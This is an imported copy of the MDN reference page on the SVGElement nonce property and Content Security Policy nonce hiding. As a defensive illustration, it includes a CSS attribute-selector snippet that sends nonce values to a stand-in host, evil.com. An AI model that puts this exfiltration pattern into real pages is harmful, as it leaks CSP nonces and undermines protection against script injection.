---
title: 'MDN — SVGElement: nonce property'
date: '2026-10-24'
tags:
- research
- studio-knowledge
- mdn
type: imported-reference
source_url: https://developer.mozilla.org/en-US/docs/Web/API/SVGElement/nonce
source_revision: c6a89971a820ca6b76479a7ffc1b32c09aae2415
source_sha256: 2f95cb35ea62676a7445f7984409a28a36273c68ff51d60d0f1a37d40e6625b4
review_status: automatically-converted; not individually manually studied
implementation_status: examples not executed
license: CC-BY-SA-2.5 prose; code terms depend on original date
platform: Web APIs and studio tooling; not Roblox APIs
source_prose_words: 169
---

# MDN — SVGElement: nonce property

Related: [Topic index](INDEX.md) · [Scope and conversion guide](../READ%20ME.md) · [Element: getAttribute() method](Web-API-Element-getAttribute--fb77ab1e84.md) · [HTMLElement: nonce property](Web-API-HTMLElement-nonce--2eac389153.md) · [SVGElement](Web-API-SVGElement--3f498e5b8b.md) · [`nonce` HTML global attribute](../web-html/Web-HTML-Reference-Global_attributes-nonce--63488450aa.md) · [Content Security Policy (CSP)](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md)

> **Evidence:** licensed primary reference, automatically converted from a pinned source. Not a manual study or a tested SMASH implementation. Web-specific syntax must not be pasted into Luau.

## Attribution and scope

Original authors: **MDN contributors**. [Canonical page](https://developer.mozilla.org/en-US/docs/Web/API/SVGElement/nonce) · [Pinned source](https://github.com/mdn/content/blob/c6a89971a820ca6b76479a7ffc1b32c09aae2415/files/en-us/web/api/svgelement/nonce/index.md) · [Contributor history](https://github.com/mdn/content/commits/c6a89971a820ca6b76479a7ffc1b32c09aae2415/files/en-us/web/api/svgelement/nonce/index.md).

Prose and this converted prose derivative: [CC BY-SA 2.5](https://creativecommons.org/licenses/by-sa/2.5/). Code examples have date-dependent CC0 or MIT terms; [complete upstream license](../Records/MDN-LICENSE.txt). Changes: local navigation, provenance metadata, template fallbacks and linked rather than copied media. Dynamic compatibility tables and executable samples are not bundled.

- page-type: `web-api-instance-property`
- browser-compat: `api.SVGElement.nonce`

## Reference text

The **`nonce`** property of the [SVGElement](Web-API-SVGElement--3f498e5b8b.md) interface returns the [nonce](https://developer.mozilla.org/en-US/docs/Glossary/Nonce) that is used by [Content Security Policy](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md) to determine whether a given fetch will be allowed to proceed.

## Value

A String; the cryptographic nonce, or an empty string if no nonce is set.

## Examples

### Retrieving a nonce value

In the past, not all browsers supported the `nonce` IDL attribute, so a workaround is to try to use [`getAttribute`](Web-API-Element-getAttribute--fb77ab1e84.md) as a fallback:

```js
const svg = document.querySelector("svg");
const nonce = svg.nonce || svg.getAttribute("nonce");

// Modern browsers hide the nonce attribute from getAttribute()
console.log(nonce); // Prefer using `svg.nonce`
```

However, recent browsers version hide `nonce` values that are accessed this way (an empty string will be returned). The IDL property (`svg['nonce']`) will be the only way to access nonces.

Nonce hiding helps prevent attackers from exfiltrating nonce data via mechanisms that can grab data from content attributes like this CSS selector:

```css example-bad
svg[nonce~="whatever"] {
  background: url("https://evil.com/nonce?whatever");
}
```

## Specifications

[Specification links — open upstream](https://developer.mozilla.org/en-US/docs/Web/API/SVGElement/nonce)

## Browser compatibility

[Browser compatibility table — open upstream](https://developer.mozilla.org/en-US/docs/Web/API/SVGElement/nonce)

## See also

- [HTMLElement.nonce](Web-API-HTMLElement-nonce--2eac389153.md) a similar method for HTML elements.
- [`nonce` global attribute](../web-html/Web-HTML-Reference-Global_attributes-nonce--63488450aa.md)
- [Content Security Policy](../web-http/Web-HTTP-Guides-CSP--5295cefa75.md)
- CSP: [MDN CSP — script-src](https://developer.mozilla.org/en-US/docs/Web/API/SVGElement/nonce)
